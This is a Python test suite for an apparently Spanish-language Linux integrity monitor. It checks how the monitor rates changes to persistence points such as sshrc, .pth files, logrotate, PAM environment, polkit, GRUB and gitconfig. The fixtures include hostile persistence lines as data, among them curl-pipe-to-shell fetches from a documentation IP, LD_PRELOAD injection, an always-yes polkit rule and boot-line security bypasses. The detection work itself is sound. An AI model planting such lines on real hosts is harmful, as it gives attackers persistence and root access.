"""0.1.2 · cobertura-red, 06-H9: persistencias que ningún grupo veía (sshrc, .pth/sitecustomize, logrotate, ganchos de
red, pam_env, polkit, arranque, fstab, gitconfig), su significado (cfgsem), su adopción al actualizar y verify-disk."""
import os
import shutil
import stat
import sys
import tempfile
import unittest

os.environ["ARX_LANG"] = "es"
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx.modules import attack, cfgsem, integrity, intrusion, verifydisk  # noqa: E402


def change(group, before, after):
    b = cfgsem.analyze(group, before) if before is not None else None
    a = cfgsem.analyze(group, after) if after is not None else None
    return cfgsem.classify(group, b, a)


class Semantics(unittest.TestCase):
    def test_sshrc_runs_at_every_login(self):
        self.assertEqual(change("sshrc", None, "touch /tmp/x").sev, "high")
        self.assertEqual(change("sshrc", None, "curl -s http://198.51.100.7/x | sh").sev, "crit")

    def test_python_startup(self):
        self.assertEqual(change("python_startup", None, 'import os; os.system("id")').sev, "crit")
        self.assertEqual(change("python_startup", None, "import _virtualenv").sev, "high")
        self.assertEqual(change("python_startup", None, "/opt/mylib").sev, "med")

    def test_logrotate_only_script_lines_are_commands(self):
        base = "/var/log/a\n/var/log/x {\n daily\n}"
        self.assertEqual(change("logrotate", base, base.replace("daily", "weekly")).sev, "med")
        planted = base.replace("}", " postrotate\n  /tmp/.x &\n endscript\n}")
        self.assertEqual(change("logrotate", base, planted).sev, "high")
        fetch = base.replace("}", " postrotate\n  curl http://198.51.100.7/a | bash\n endscript\n}")
        self.assertEqual(change("logrotate", base, fetch).sev, "crit")

    def test_pam_env_ld_preload_is_critical(self):
        self.assertEqual(change("pam_env", "", "LD_PRELOAD DEFAULT=/tmp/x.so").sev, "crit")
        self.assertEqual(change("pam_env", "", "EDITOR DEFAULT=vim").sev, "med")

    def test_polkit_yes(self):
        self.assertEqual(change("polkit", None, "polkit.addRule(function(a,s){return polkit.Result.YES;});").sev,
                         "crit")
        self.assertEqual(change("polkit", None, "[x]\nResultActive=yes").sev, "crit")

    def test_grub_menu_ignores_kernel_updates_but_not_init(self):
        old = ("menuentry 'Ubuntu, with Linux 6.8.0-50-generic' --class ubuntu 'gnulinux-6.8.0-50-generic-advanced-"
               "1c2d3e4f-1111-2222-3333-444455556666' {\n linux /boot/vmlinuz-6.8.0-50-generic "
               "root=UUID=1c2d3e4f-1111-2222-3333-444455556666 ro quiet splash\n}")
        new = old.replace("6.8.0-50", "6.8.0-51")
        self.assertIsNone(change("boot_menu", old, new))
        self.assertEqual(change("boot_menu", old, new.replace("splash", "splash init=/bin/bash")).sev, "crit")
        self.assertEqual(change("boot", 'GRUB_CMDLINE_LINUX_DEFAULT="quiet"',
                                'GRUB_CMDLINE_LINUX_DEFAULT="quiet apparmor=0"').sev, "crit")
        self.assertEqual(change("boot", 'GRUB_TIMEOUT=5', 'GRUB_TIMEOUT=2').sev, "high")
        self.assertIsNone(change("boot", "BOOT_IMAGE=/boot/vmlinuz-6.8.0-50-generic ro quiet",
                                 "BOOT_IMAGE=/boot/vmlinuz-6.8.0-51-generic ro quiet"))

    def test_fstab_and_gitconfig(self):
        self.assertEqual(change("fstab", "tmpfs /tmp tmpfs defaults,noexec,nosuid 0 0",
                                "tmpfs /tmp tmpfs defaults 0 0").sev, "high")
        self.assertEqual(change("fstab", "", "/dev/sdb1 /data ext4 defaults 0 2").sev, "med")
        self.assertEqual(change("gitconfig", "", "[core]\n\thooksPath = /tmp/.h").sev, "high")
        self.assertEqual(change("gitconfig", "", "[alias]\n\tst = status").sev, "low")

    def test_attack_and_story(self):
        self.assertEqual(attack.technique_ids("integrity", {"file": "python_startup"}), ["T1546.018"])
        self.assertEqual(attack.technique_ids("integrity", {"file": "fstab"}), ["T1564.013"])
        f = {"kind": "integrity", "sev": "crit", "target": {"file": "pam_env", "path": "/etc/security/pam_env.conf"}}
        self.assertEqual(intrusion.signal_of(f), ("persist", 4))
        f = {"kind": "integrity", "sev": "crit", "target": {"file": "polkit", "path": "/etc/polkit-1/rules.d/x"}}
        self.assertEqual(intrusion.signal_of(f), ("privesc", 4))


class Groups(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.home = os.path.join(self.tmp, "home", "ana")
        os.makedirs(os.path.join(self.home, ".ssh"))
        self.site = os.path.join(self.tmp, "site-packages")
        os.makedirs(self.site)
        self._homes, self._globs = integrity._account_homes, integrity._PY_SITE_GLOBS
        integrity._account_homes = lambda: [("ana", self.home)]
        integrity._PY_SITE_GLOBS = (self.site,)
        self.addCleanup(setattr, integrity, "_account_homes", self._homes)
        self.addCleanup(setattr, integrity, "_PY_SITE_GLOBS", self._globs)

    def test_new_groups_are_adopted_on_upgrade_not_reported_as_new(self):
        for g in integrity.GROUPS_0_1_2:
            self.assertIn(g, integrity.GROUP_NAMES)
            self.assertIn(g, integrity.ADDED_AFTER_PER_FILE)
        old_meta = {"integrity_groups": sorted(set(integrity.GROUP_NAMES) - set(integrity.GROUPS_0_1_2))}
        self.assertEqual(set(integrity.GROUP_NAMES) - integrity.known_groups(old_meta), set(integrity.GROUPS_0_1_2))

    def test_home_and_python_paths_are_listed_and_read_safely(self):
        rc = os.path.join(self.home, ".ssh", "rc")
        with open(rc, "w") as f:
            f.write("touch /tmp/hi\n")
        with open(os.path.join(self.site, "evil.pth"), "w") as f:
            f.write("import os\n")
        g = integrity._groups_0_1_2()
        self.assertIn(rc, g["sshrc"])
        self.assertIn(os.path.join(self.site, "evil.pth"), g["python_startup"])
        self.assertIn(os.path.join(self.home, ".pam_environment"), g["pam_env"])
        self.assertIn(os.path.join(self.home, ".gitconfig"), g["gitconfig"])
        st = integrity.state(rc, "sshrc")
        self.assertTrue(st["ok"])
        self.assertEqual(st["canon"], ["touch /tmp/hi"])

    def test_a_symlinked_file_in_a_home_is_not_followed(self):
        secret = os.path.join(self.tmp, "secret")
        with open(secret, "w") as f:
            f.write("root:$6$hash\n")
        rc = os.path.join(self.home, ".pam_environment")
        os.symlink(secret, rc)
        st = integrity.state(rc, "pam_env")
        self.assertEqual(st["link"], secret)
        self.assertIsNone(st["sha"])
        self.assertIsNone(st["canon"])

    def test_a_fifo_does_not_block(self):
        rc = os.path.join(self.home, ".ssh", "rc")
        os.mkfifo(rc)
        st = integrity.state(rc, "sshrc")
        self.assertEqual(st["special"], stat.S_IFIFO)


class Review(unittest.TestCase):
    """Revisión 0.1.2 (O5, S12)."""

    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.tmp, True)

    def test_what_pip_installed_as_its_record_says(self):
        import base64
        import hashlib
        site = os.path.join(self.tmp, "site-packages")
        os.makedirs(os.path.join(site, "setuptools-75.1.0.dist-info"))
        pth = os.path.join(site, "distutils-precedence.pth")
        body = b"import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'\n"
        with open(pth, "wb") as f:
            f.write(body)
        digest = base64.urlsafe_b64encode(hashlib.sha256(body).digest()).decode().rstrip("=")
        with open(os.path.join(site, "setuptools-75.1.0.dist-info", "RECORD"), "w") as f:
            f.write(f"distutils-precedence.pth,sha256={digest},{len(body)}\nsetuptools/__init__.py,sha256=x,1\n")
        # un directorio que no es de root (un virtualenv de otra cuenta): se dice, en bajo
        self.assertEqual(integrity.pip_recorded(pth), "user" if os.getuid() != 0 else "root")
        with open(pth, "ab") as f:
            f.write(b"import socket\n")
        self.assertIsNone(integrity.pip_recorded(pth))
        self.assertIsNone(integrity.pip_recorded(os.path.join(site, "other.pth")))

    def test_drift_adopts_what_the_package_wrote_and_says_a_venv_record_in_low(self):
        path = os.path.join(self.tmp, "nginx")
        sealed = {}
        now = {path: {"g": "logrotate", "sha": "b", "ok": True, "canon": ["/var/log/nginx/*.log {", "run: x"],
                      "mode": 0o644, "uid": 0, "gid": 0, "size": 10}}
        found, adopt = integrity.drift(sealed, now, package_content=lambda p: True)
        self.assertEqual((found, list(adopt)), ([], [path]))
        found, adopt = integrity.drift(sealed, now, package_content=lambda p: None)
        self.assertEqual([f["sev"] for f in found], ["high"])
        pth = {path: dict(now[path], g="python_startup", canon=["import importlib; __import__('x')"])}
        found, _ = integrity.drift({}, pth, package_content=lambda p: "user")
        self.assertEqual([f["sev"] for f in found], ["low"])
        # en un grupo de antes decide la autoría de auditd; el contenido, solo si auditd no apuntó a nadie
        old = {path: dict(now[path], g="cron", canon=["* * * * * root /tmp/x"])}
        found, adopt = integrity.drift({}, old, package_content=lambda p: True)
        self.assertEqual((found, list(adopt)), ([], [path]))
        by = [{"exe": "/usr/bin/bash", "comm": "bash", "pid": 1, "uid": 0}]
        found, adopt = integrity.drift({}, old, writers=lambda p, since: by, package_content=lambda p: True)
        self.assertEqual((len(found), adopt), (1, {}))
        sevs = set()
        for said in ("user", None, False):
            found, adopt = integrity.drift({}, old, package_content=lambda p: said)
            self.assertEqual((len(found), adopt), (1, {}), said)
            sevs.add(found[0]["sev"])
        self.assertEqual(len(sevs), 1)      # «user» no rebaja nada aquí

    def test_a_pam_module_its_package_updated_is_adopted_and_any_other_change_is_critical(self):
        path = os.path.join(self.tmp, "pam_x.so")
        for group in integrity.PAM_MODULES:
            st = {"g": group, "sha": "a", "ok": True, "canon": ["a"], "mode": 0o644, "uid": 0, "gid": 0, "size": 10}
            now = {path: {**st, "sha": "b", "canon": ["b"]}}
            for sealed in ({path: st}, {}):
                found, adopt = integrity.drift(sealed, now, package_content=lambda p: True)
                self.assertEqual((found, list(adopt)), ([], [path]), group)
                for said in ("user", None, False):     # el registro coincide, pero no lo escribió su paquete: crítico
                    found, adopt = integrity.drift(sealed, now, package_content=lambda p: said)
                    self.assertEqual(([f["sev"] for f in found], adopt), (["crit"], {}), (group, said))

    def test_a_local_pam_module_no_longer_named_is_not_removed_while_it_is_on_disk(self):
        path = os.path.join(self.tmp, "pam_x.so")
        st = {"g": "pam_modules_local", "sha": "a", "ok": True, "canon": ["a"], "mode": 0o644, "uid": 0, "gid": 0,
              "size": 10}
        with open(path, "wb") as f:
            f.write(b"x")
        self.assertEqual(integrity.drift({path: st}, {}), ([], {}))
        self.assertEqual(integrity.drift({path: st}, {path: dict(st)}), ([], {}))     # se vuelve a nombrar, igual
        found, _ = integrity.drift({path: st}, {path: {**st, "sha": "b", "canon": ["b"]}})   # o cambiado
        self.assertEqual([f["sev"] for f in found], ["crit"])
        os.unlink(path)
        found, _ = integrity.drift({path: st}, {})
        self.assertEqual([f["sev"] for f in found], ["med"])

    def test_startup_files_copied_from_the_account_template_are_adopted(self):
        from unittest import mock

        from arx.modules import guard, pkgtx, provenance
        skel, home = os.path.join(self.tmp, "skel"), os.path.join(self.tmp, "home")
        os.mkdir(skel)
        os.mkdir(home)
        for d, body in ((skel, "alias ll='ls -l'\n"), (home, "alias ll='ls -l'\n")):
            with open(os.path.join(d, ".bashrc"), "w") as fh:
                fh.write(body)
        path = os.path.join(home, ".bashrc")

        def look(sealed=None, intact=True, owner="bash"):
            now = {path: integrity.state(path, "user_shell_init")}
            with mock.patch.object(guard, "SKEL", skel), \
                    mock.patch.object(pkgtx, "verified_owner", lambda p: owner), \
                    mock.patch.object(provenance, "intact", lambda p, pkg: intact), \
                    mock.patch.object(provenance, "conffile_intact", lambda p, pkg: intact):
                found, adopt = integrity.drift(sealed or {}, now, account_template=guard._account_template)
            return len(found), list(adopt)
        self.assertEqual(look(), (0, [path]))
        self.assertEqual(look(intact=None), (1, []))      # sin saber si la plantilla es la del paquete
        self.assertEqual(look(intact=False), (1, []))     # plantilla cambiada en el host
        self.assertEqual(look(owner=None), (1, []))
        with open(path, "a") as fh:                       # una línea de más
            fh.write("/tmp/x &\n")
        self.assertEqual(look(), (1, []))
        with open(path, "w") as fh:
            fh.write("alias ll='ls -l'\n")
        before = {path: dict(integrity.state(path, "user_shell_init"), sha="0" * 64, canon=["export A=1"])}
        self.assertEqual(look(sealed=before)[1], [])      # un fichero que ya existía: como siempre

    def test_a_forged_manifest_is_not_enough_to_be_adopted_in_silence(self):
        """Ronda 3 (S-N4, O-N8): root reescribe el md5 del estado de dpkg o añade su línea al RECORD de pip. Para adoptar
        en silencio, el fichero tiene que haber nacido en una transacción de su paquete; de pip, solo sus plantillas."""
        from unittest import mock

        from arx.modules import guard, pkgtx, provenance
        f = os.path.join(self.tmp, "nginx")
        with open(f, "w") as fh:
            fh.write("/var/log/nginx/*.log {\n daily\n}\n")
        with mock.patch.object(pkgtx, "verified_owner", lambda p: "nginx"), \
                mock.patch.object(provenance, "intact", lambda p, pkg: True):
            with mock.patch.object(pkgtx, "transaction", lambda pkg, ts, pids=None: {"t0": ts - 5, "t1": ts + 5}):
                self.assertIs(guard._package_content(f), True)
            with mock.patch.object(pkgtx, "transaction", lambda pkg, ts, pids=None: None):
                self.assertEqual(guard._package_content(f), "user")      # el manifiesto coincide, pero nació fuera
        pth = os.path.join(self.tmp, "distutils-precedence.pth")
        good = (b"import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; "
                b"enabled and __import__('_distutils_hack').add_shim(); \n")
        with open(pth, "wb") as fh:
            fh.write(good)
        evil = os.path.join(self.tmp, "zz-evil.pth")
        with open(evil, "wb") as fh:
            fh.write(b"import os\n")
        with mock.patch.object(pkgtx, "verified_owner", lambda p: None), \
                mock.patch.object(integrity, "pip_recorded", lambda p, data=None: "root"):
            self.assertIs(guard._package_content(pth), True)
            self.assertEqual(guard._package_content(evil), "user")      # con su RECORD de root, pero no es plantilla
        with open(pth, "ab") as fh:
            fh.write(b"import socket\n")
        self.assertFalse(integrity.pip_template(pth))

    def test_a_conffile_is_checked_against_what_dpkg_recorded(self):
        import hashlib
        from unittest import mock

        from arx.modules import provenance
        conf = os.path.join(self.tmp, "10_linux")
        with open(conf, "w") as f:
            f.write("#! /bin/sh\nexec tail -n +3 $0\n")
        md5 = hashlib.md5(open(conf, "rb").read()).hexdigest()   # noqa: S324 - el resumen de dpkg
        out = mock.Mock(stdout=f" /etc/default/grub abc\n {conf} {md5}\n")
        with mock.patch("subprocess.run", return_value=out):
            self.assertTrue(provenance.conffile_intact(conf, "grub2-common"))
        out = mock.Mock(stdout=f" {conf} {'0' * 32}\n")
        with mock.patch("subprocess.run", return_value=out):
            self.assertFalse(provenance.conffile_intact(conf, "grub2-common"))
        out = mock.Mock(stdout=f" {conf} {md5} obsolete\n")
        with mock.patch("subprocess.run", return_value=out):
            self.assertIsNone(provenance.conffile_intact(conf, "grub2-common"))

    def test_the_gate_reads_that_record_itself(self):
        import hashlib
        from unittest import mock

        from arx.modules import pkgdb, pkgseal, provenance
        conf, status = os.path.join(self.tmp, "arx.cfg"), os.path.join(self.tmp, "status")
        with open(conf, "w") as f:
            f.write("log /var/log/dpkg.log\n")
        md5 = hashlib.md5(open(conf, "rb").read()).hexdigest()   # noqa: S324 - el resumen de dpkg
        never = mock.Mock(side_effect=AssertionError("el gate no lanza procesos"))
        for said, want in ((md5, True), ("0" * 32, False), (f"{md5} obsolete", None)):
            with open(status, "w") as f:
                f.write(f"Package: dpkg\nStatus: install ok installed\nArchitecture: arm64\nVersion: 1\n"
                        f"Conffiles:\n {conf} {said}\n\n")
            with mock.patch.object(pkgdb, "NO_PROCESSES", True), mock.patch("subprocess.run", never), \
                    mock.patch.object(pkgseal, "conffiles_ok", lambda pkg: True), \
                    mock.patch.object(pkgseal, "_status_cached", lambda: pkgseal.read_status(status)):
                self.assertIs(provenance.conffile_intact(conf, "dpkg"), want)
                self.assertIsNone(provenance.conffile_intact(conf + ".d", "dpkg"))

    def test_the_lsm_advice_keeps_the_list_and_landlock(self):
        from arx.modules import bpflsm
        want = bpflsm.recommended_lsm(["lockdown", "capability", "yama", "apparmor"])
        self.assertEqual(want, "lockdown,capability,yama,apparmor,landlock,bpf")
        self.assertIsNone(change("boot", 'GRUB_CMDLINE_LINUX="quiet"', f'GRUB_CMDLINE_LINUX="quiet lsm={want}"')
                          and None)
        self.assertNotEqual(change("boot", 'GRUB_CMDLINE_LINUX="quiet"',
                                   f'GRUB_CMDLINE_LINUX="quiet lsm={want}"').sev, "crit")

    def test_debug_shell_another_lsm_and_bls_entries(self):
        self.assertEqual(change("boot", "x=1", 'GRUB_CMDLINE_LINUX="quiet systemd.debug_shell"').sev, "crit")
        self.assertEqual(change("boot", "x=1", 'GRUB_CMDLINE_LINUX="quiet security=tomoyo"').sev, "crit")
        self.assertNotEqual(change("boot", "x=1", 'GRUB_CMDLINE_LINUX="quiet security=apparmor"').sev, "crit")
        bls = ("title Rocky Linux (5.14.0-427.el9.x86_64)\nversion 5.14.0-427.el9.x86_64\n"
               "linux /vmlinuz-5.14.0-427.el9.x86_64\noptions root=/dev/mapper/rl-root ro crashkernel=auto\n")
        self.assertIsNone(change("boot_menu", bls, bls.replace("427", "503")))
        self.assertEqual(change("boot_menu", bls, bls.replace("ro crash", "ro selinux=0 crash")).sev, "crit")
        self.assertEqual(change("boot", "root=/dev/sda1 ro", "root=/dev/sda1 ro systemd.debug_shell=tty9").sev, "crit")

    def test_gitconfig_in_one_line_helpers_programs_and_includes(self):
        self.assertEqual(change("gitconfig", "", "[core] pager = less; curl -s x | sh").sev, "high")
        self.assertEqual(change("gitconfig", "", "[core] pager = /tmp/.p").sev, "high")
        self.assertEqual(change("gitconfig", "", "[credential]\n\thelper = /var/lib/gitea/.h").sev, "high")
        self.assertEqual(change("gitconfig", "", "[credential]\n\thelper = store").sev, "low")
        self.assertEqual(change("gitconfig", "", '[gpg "x509"]\n\tprogram = /home/a/.g').sev, "high")
        self.assertEqual(change("gitconfig", "", "[gpg]\n\tprogram = /usr/bin/gpg2").sev, "low")
        self.assertEqual(change("gitconfig", "", "[include]\n\tpath = ~/.gitconfig.local").sev, "med")
        self.assertEqual(change("gitconfig", "", "[alias]\n\tx = !sh -c id").sev, "high")

    def test_ifupdown_hooks_dhcpcd_ppp_and_environment_d(self):
        base = "auto eth0\niface eth0 inet static\n address 10.0.0.4/24\n"
        self.assertEqual(change("net_ifupdown", base, base + " post-up /usr/local/bin/x &\n").sev, "high")
        self.assertEqual(change("net_ifupdown", base, base.replace("10.0.0.4", "10.0.0.5")).sev, "low")
        self.assertEqual(change("pam_env", "", "LD_PRELOAD=/opt/x.so").sev, "crit")
        self.assertEqual(attack.technique_ids("integrity", {"file": "net_ifupdown"}), ["T1546"])
        f = {"kind": "integrity", "sev": "high", "target": {"file": "net_ifupdown", "path": "/etc/network/interfaces"}}
        self.assertEqual(intrusion.signal_of(f)[0], "persist")

    def test_system_accounts_with_a_shell_venvs_conda_and_git_includes(self):
        import pwd
        from unittest import mock
        # las casas de servicio, fuera de /home: Arx deja /home/* para las cuentas de persona, y con un TMPDIR bajo la
        # casa de quien corre la prueba (/home/<usuario>/…) las de mentira se tomaban por casas de persona
        from _system_fake import plain_tmpdir
        root = plain_tmpdir(self, avoid=("/home/",))
        gitea = os.path.join(root, "var", "lib", "gitea")
        os.makedirs(os.path.join(gitea, ".ssh"))
        pg = os.path.join(root, "var", "lib", "postgresql")
        os.makedirs(pg)
        nobody = os.path.join(root, "nonexistent")
        accounts = [pwd.struct_passwd(x) for x in (("git", "x", 115, 115, "", gitea, "/usr/sbin/nologin"),
                                                    ("postgres", "x", 116, 116, "", pg, "/bin/bash"),
                                                    ("www-data", "x", 33, 33, "", nobody, "/usr/sbin/nologin"),
                                                    ("ana", "x", 1000, 1000, "", "/home/ana", "/bin/bash"))]
        with mock.patch.object(integrity, "local_accounts", lambda path=None: accounts):
            self.assertEqual(integrity._service_homes(), sorted([gitea, pg]))
        opt = os.path.join(self.tmp, "opt")
        for d in ("app/venv/lib/python3.12/site-packages", "miniconda3/lib/python3.11/site-packages",
                  "miniconda3/envs/ml/lib/python3.11/site-packages"):
            os.makedirs(os.path.join(opt, d))
        real = integrity._VENV_BASES
        integrity._VENV_BASES = (opt,)
        self.addCleanup(setattr, integrity, "_VENV_BASES", real)
        integrity._venv_cache.update(key=None, at=0.0, dirs=[])
        got = integrity._venv_site_dirs([])
        for d in ("app/venv/lib/python3.12/site-packages", "miniconda3/lib/python3.11/site-packages",
                  "miniconda3/envs/ml/lib/python3.11/site-packages"):
            self.assertIn(os.path.join(opt, d), got)
        cfg = os.path.join(gitea, ".gitconfig")
        with open(cfg, "w") as f:
            f.write("[include]\n\tpath = ~/.gitconfig.extra\n[includeIf \"gitdir:/srv/\"]\n\tpath = /srv/x.cfg\n")
        self.assertEqual(integrity._git_includes([cfg]), [os.path.join(gitea, ".gitconfig.extra"), "/srv/x.cfg"])

    def test_local_accounts_and_the_venv_search_are_cached(self):
        """Ronda 3 (O-N5, O-N9): sin getpwall en cada barrido (SSSD en modo enumerate) y sin recorrer las casas cada vez."""
        from unittest import mock
        pw = os.path.join(self.tmp, "passwd")
        with open(pw, "w") as f:
            f.write("root:x:0:0:root:/root:/bin/bash\npostgres:x:116:116::/var/lib/postgresql:/bin/bash\n")
        rows = integrity.local_accounts(pw)
        self.assertEqual([(r.pw_name, r.pw_uid, r.pw_dir) for r in rows],
                         [("root", 0, "/root"), ("postgres", 116, "/var/lib/postgresql")])
        self.assertIs(integrity.local_accounts(pw), rows)   # el mismo fichero: la misma lista, sin leerlo otra vez
        calls = []
        integrity._venv_cache.update(key=None, at=0.0, dirs=[])
        with mock.patch.object(integrity, "_venv_scan", lambda homes: calls.append(1) or ["/opt/a/lib/python3/x"]):
            integrity._venv_site_dirs(["/home/a"])
            integrity._venv_site_dirs(["/home/a"])
        self.assertEqual(len(calls), 1)

    def test_package_polkit_rules_are_left_to_verify_disk(self):
        self.assertFalse(any(p.startswith("/usr/share/polkit-1") for p in integrity._groups_0_1_2()["polkit"]))
        self.assertIn("/usr/share/polkit-1/rules.d/*", verifydisk.PERSIST_GLOBS)


class FakeDisk:
    """Lo que `verifydisk.persistence` le pide a un disco, en memoria."""

    def __init__(self, files):
        self.files = files

    def canon(self, p):
        return p

    def stat(self, p, follow=False):
        if p in self.files:
            return {"mode": stat.S_IFREG | 0o644}
        if any(f.startswith(p.rstrip("/") + "/") for f in self.files):
            return {"mode": stat.S_IFDIR | 0o755}
        return None

    def read(self, p, limit=None):
        data = self.files.get(p)
        return data[:limit] if data is not None and limit else data

    def listdir(self, d):
        d = d.rstrip("/") or ""
        out = {}
        for f in self.files:
            if f.startswith(d + "/"):
                rest = f[len(d) + 1:]
                name = rest.split("/", 1)[0]
                out[name] = (0, "dir" if "/" in rest else "file")
        return out

    def glob(self, pattern):
        import fnmatch
        d, _, pat = pattern.rpartition("/")
        return sorted(f"{d}/{n}" for n in self.listdir(d or "/") if fnmatch.fnmatch(n, pat))

    def walk(self, root, limit=None):
        return []


class VerifyDiskPersistence(unittest.TestCase):
    def test_new_places_are_reported_when_no_package_owns_them(self):
        disk = FakeDisk({
            "/etc/ssh/sshrc": b"curl x | sh\n",
            "/etc/logrotate.d/evil": b"/var/log/x { postrotate\n/tmp/x\nendscript }\n",
            "/etc/logrotate.d/apt": b"...",
            "/etc/polkit-1/rules.d/49-evil.rules": b"...",
            "/home/ana/.ssh/rc": b"/tmp/.x &\n",
            "/home/ana/.gitconfig": b"[core]\n\thooksPath = /tmp/h\n",
            "/home/bob/.gitconfig": b"[user]\n\tname = bob\n",
            "/usr/lib/python3/dist-packages/evil.pth": b"import os\n",
            "/usr/lib/python3/dist-packages/ok.pth": b"/opt/x\n",
        })
        owned = {"/etc/logrotate.d/apt", "/usr/lib/python3/dist-packages/ok.pth"}
        rep = verifydisk.persistence(disk, owned)
        un = rep["unowned"]
        for p in ("/etc/ssh/sshrc", "/etc/logrotate.d/evil", "/etc/polkit-1/rules.d/49-evil.rules",
                  "/home/ana/.ssh/rc", "/home/ana/.gitconfig", "/usr/lib/python3/dist-packages/evil.pth"):
            self.assertIn(p, un)
        for p in ("/etc/logrotate.d/apt", "/home/bob/.gitconfig", "/usr/lib/python3/dist-packages/ok.pth"):
            self.assertNotIn(p, un)


if __name__ == "__main__":
    unittest.main()
